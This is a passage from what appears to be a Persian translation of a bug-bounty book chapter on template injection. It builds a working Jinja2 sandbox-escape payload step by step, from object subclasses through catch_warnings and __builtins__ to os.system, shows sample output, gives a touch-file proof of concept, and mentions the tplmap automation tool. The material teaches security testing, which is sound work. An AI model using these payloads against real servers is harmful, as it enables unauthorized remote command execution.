در نهایت، از __subclasses__() برای ارجاع به همهٔ زیرکلاس‌های این کلاس استفاده می‌کنیم:

~~~text

[].__class__.__bases__[0].__subclasses__()

~~~

با استفاده از این متد، همهٔ زیرکلاس‌های کلاس object در دسترس ما قرار می‌گیرند! حالا فقط باید در یکی از این کلاس‌ها متدی پیدا کنیم که بتوان از آن برای اجرای فرمان استفاده کرد. بیایید یکی از روش‌های احتمالی اجرای کد را بررسی کنیم. پیش از ادامه به یاد داشته باشید که محیط Python همهٔ برنامه‌ها کلاس‌های یکسانی ندارد. افزون بر این، پی‌لود بعدی شاید در همهٔ برنامه‌های هدف کار نکند.

تابع __import__ که می‌توان از آن برای واردکردن ماژول‌ها استفاده کرد، یکی از تابع‌های داخلی Python است. اما چون Jinja2 دسترسی مستقیم به آن را مسدود می‌کند، باید از طریق ماژول builtins به آن دسترسی پیدا کنید. این ماژول دسترسی مستقیم به همهٔ کلاس‌ها و تابع‌های داخلی Python را فراهم می‌کند. بیشتر ماژول‌های Python ویژگی‌ای به نام __builtins__ دارند که به ماژول builtins ارجاع می‌دهد؛ پس می‌توانید با ارجاع به ویژگی __builtins__ ماژول builtins را بازیابی کنید.

در میان همهٔ زیرکلاس‌های موجود در [].__class__.__bases__[0].__subclasses__()، کلاسی به نام catch_warnings وجود دارد. برای ساخت بهره‌برداری از همین زیرکلاس استفاده می‌کنیم. برای پیداکردن زیرکلاس catch_warnings، حلقه‌ای را در کد قالب تزریق کنید تا دنبالش بگردد:

~~~text

1 {% for x in [].__class__.__bases__[0].__subclasses__() %}
2 {% if 'catch_warnings' in x.__name__ %}
3 {{x()}}
{%endif%}
{%endfor%}

~~~

این حلقه میان همهٔ کلاس‌های [].__class__.__bases__[0].__subclasses__() می‌گردد ۱ و کلاسی را پیدا می‌کند که نامش رشتهٔ catch_warnings را در بر دارد ۲. سپس نمونه‌ای از آن کلاس می‌سازد ۳. اشیای کلاس catch_warnings ویژگی‌ای به نام _module دارند که به ماژول warnings ارجاع می‌دهد.

در پایان، از ارجاع به این ماژول برای ارجاع به ماژول builtins استفاده می‌کنیم:

~~~text

{% for x in [].__class__.__bases__[0].__subclasses__() %}
{% if 'catch_warnings' in x.__name__ %}
{{x()._module.__builtins__}}
{%endif%}
{%endfor%}

~~~

باید فهرستی از کلاس‌ها و تابع‌های داخلی، از جمله تابع __import__، ببینید:

~~~text

{'__name__': 'builtins', '__doc__': "Built-in functions, exceptions, and other objects.\n\
nNoteworthy: None is the 'nil' object; Ellipsis represents '...' in slices.", '__package__':
'', '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': ModuleSpec(name=
'builtins', loader=<class '_frozen_importlib.BuiltinImporter'>), '__build_class__': <built-in
function __build_class__>, '__import__': <built-in function __import__>, 'abs': <built-in

~~~

تزریق در قالب ۲۷۱ فصل ۱۶

<!-- source-page:298 -->

~~~text

function abs>, 'all': <built-in function all>, 'any': <built-in function any>, 'ascii':
<built-in function ascii>, 'bin': <built-in function bin>, 'breakpoint': <built-in function
breakpoint>, 'callable': <built-in function callable>, 'chr': <built-in function chr>,
'compile': <built-in function compile>, 'delattr': <built-in function delattr>, 'dir':
<built-in function dir>, 'divmod': <built-in function divmod>, 'eval': <built-in function
eval>, 'exec': <built-in function exec>, 'format': <built-in function format>, 'getattr':
<built-in function getattr>, 'globals': <built-in function globals>, 'hasattr': <built-in
function hasattr>, 'hash': <built-in function hash>, 'hex': <built-in function hex>, 'id':
<built-in function id>, 'input': <built-in function input>, 'isinstance': <built-in function
isinstance>, 'issubclass': <built-in function issubclass>, 'iter': <built-in function iter>,
'len': <built-in function len>, 'locals': <built-in function locals>, 'max': <built-in function
max>, 'min': <built-in function min>, 'next': <built-in function next>, 'oct': <built-in
function oct>, 'ord': <built-in function ord>, 'pow': <built-in function pow>, 'print':
<built-in function print>, 'repr': <built-in function repr>, 'round': <built-in function
round>, 'setattr': <built-in function setattr>, 'sorted': <built-in function sorted>, 'sum':
<built-in function sum>, 'vars': <built-in function vars>, 'None': None, 'Ellipsis': Ellipsis,
'NotImplemented': NotImplemented, 'False': False, 'True': True, 'bool': <class 'bool'>,
'memoryview': <class 'memoryview'>, 'bytearray': <class 'bytearray'>, 'bytes': <class 'bytes'>,
'classmethod': <class 'classmethod'>, ...}

~~~

حالا راهی برای دسترسی به قابلیت import داریم! ازآنجاکه کلاس‌ها و تابع‌های داخلی در یک فرهنگ‌واژهٔ Python ذخیره شده‌اند، می‌توانید با ارجاع به کلید مربوط به مدخل آن تابع در فرهنگ‌واژه به تابع __import__ دسترسی پیدا کنید:

~~~text

{% for x in [].__class__.__bases__[0].__subclasses__() %}
{% if 'catch_warnings' in x.__name__ %}
{{x()._module.__builtins__['__import__']}}
{%endif%}
{%endfor%}

~~~

حالا می‌توانیم از تابع __import__ برای واردکردن ماژول os استفاده کنیم. برای واردکردن ماژول با __import__ باید نام آن را به‌عنوان آرگومان بدهید. در اینجا ماژول os را وارد می‌کنیم تا به تابع system() دسترسی پیدا کنیم:

~~~text

{% for x in [].__class__.__bases__[0].__subclasses__() %}
{% if 'catch_warnings' in x.__name__ %}
{{x()._module.__builtins__['__import__']('os')}}
{%endif%}
{%endfor%}

~~~

در پایان، تابع system() را فراخوانی کنید و فرمانی را که می‌خواهیم اجرا شود به‌عنوان آرگومان system() بگذارید:

~~~text

{% for x in [].__class__.__bases__[0].__subclasses__() %}
{% if 'catch_warnings' in x.__name__ %}
{{x()._module.__builtins__['__import__']('os').system('ls')}}
{%endif%}
{%endfor%}

~~~


<!-- source-page:299 -->

باید نتیجهٔ فرمان ls را دریافت کنید. این فرمان محتویات دایرکتوری فعلی را فهرست می‌کند. اجرای فرمان را به دست آورده‌اید! اکنون باید بتوانید با این تزریق قالب، فرمان‌های سیستمی دلخواه را اجرا کنید.

## فرستادن پی‌لود برای آزمایش

برای آزمایش، باید کدی اجرا کنید که به سامانهٔ هدف آسیب نزند. یکی از روش‌های رایج برای اثبات اینکه اجرای فرمان را به دست آورده‌اید و به سیستم‌عامل دسترسی پیدا کرده‌اید، ساختن فایلی با نامی مشخص در سامانه است؛ مثلاً template_injection_by_YOUR_BUG_BOUNTY_USERNAME.txt تا معلوم باشد فایل بخشی از اثبات مفهومی شماست. از فرمان touch برای ساخت فایل با نام مشخص‌شده در دایرکتوری فعلی استفاده کنید:

~~~text

{% for x in [].__class__.__bases__[0].__subclasses__() %}
{% if 'warning' in x.__name__ %}
{{x()._module.__builtins__['__import__']('os').system('touch template_injection_by_vickie
.txt')}}
{%endif%}
{%endfor%}

~~~

موتورهای قالب مختلف به روش‌های متفاوتی برای تشدید حمله نیاز دارند. اگر بررسی این موضوع برایتان جالب است، پیشنهاد می‌کنم بیشتر درباره‌اش پژوهش کنید. اجرای کد و فرار از sandbox واقعاً موضوع‌های جذابی هستند.

در فصل ۱۸ بیشتر دربارهٔ اجرای کد دلخواه در سامانه‌های هدف صحبت می‌کنیم. اگر به یادگیری بیشتر دربارهٔ فرار از sandbox علاقه دارید، مقاله‌های زیر این موضوع را با جزئیات بیشتری بررسی می‌کنند (مثال این فصل بر اساس نکته‌ای از Programmer Help ساخته شده است):

- CTF Wiki، https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/
- HackTricks، https://book.hacktricks.xyz/misc/basic-python/bypass-python-sandboxes/
- Programmer Help، https://programmer.help/blogs/python-sandbox-escape.html

## خودکارسازی تزریق قالب

توسعهٔ بهره‌برداری برای هر سامانه‌ای که هدف می‌گیرید می‌تواند زمان‌بر باشد. خوشبختانه قالب‌ها اغلب بهره‌برداری‌های شناخته‌شده‌ای را در بر دارند که دیگران کشف کرده‌اند؛ بنابراین وقتی آسیب‌پذیری تزریق قالب پیدا کردید، بهتر است برای کارآمدترشدن فرایند بهره‌برداری را خودکار کنید.

ابزاری به نام tplmap (https://github.com/epinna/tplmap/) برای خودکارسازی فرایند تزریق قالب ساخته شده است. این ابزار می‌تواند تزریق قالب را اسکن کند، موتور قالب مورداستفاده را مشخص کند و بهره‌برداری بسازد. با اینکه از همهٔ موتورهای قالب پشتیبانی نمی‌کند، باید برای پرکاربردترین آن‌ها نقطهٔ شروع خوبی فراهم کند.

تزریق در قالب ۲۷۳ فصل ۱۶

<!-- source-page:300 -->

## نخستین تزریق قالب خود را پیدا کنید!

وقت آن است که با دنبال‌کردن گام‌هایی که در این فصل بررسی کردیم، نخستین آسیب‌پذیری تزریق قالب خود را پیدا کنید:
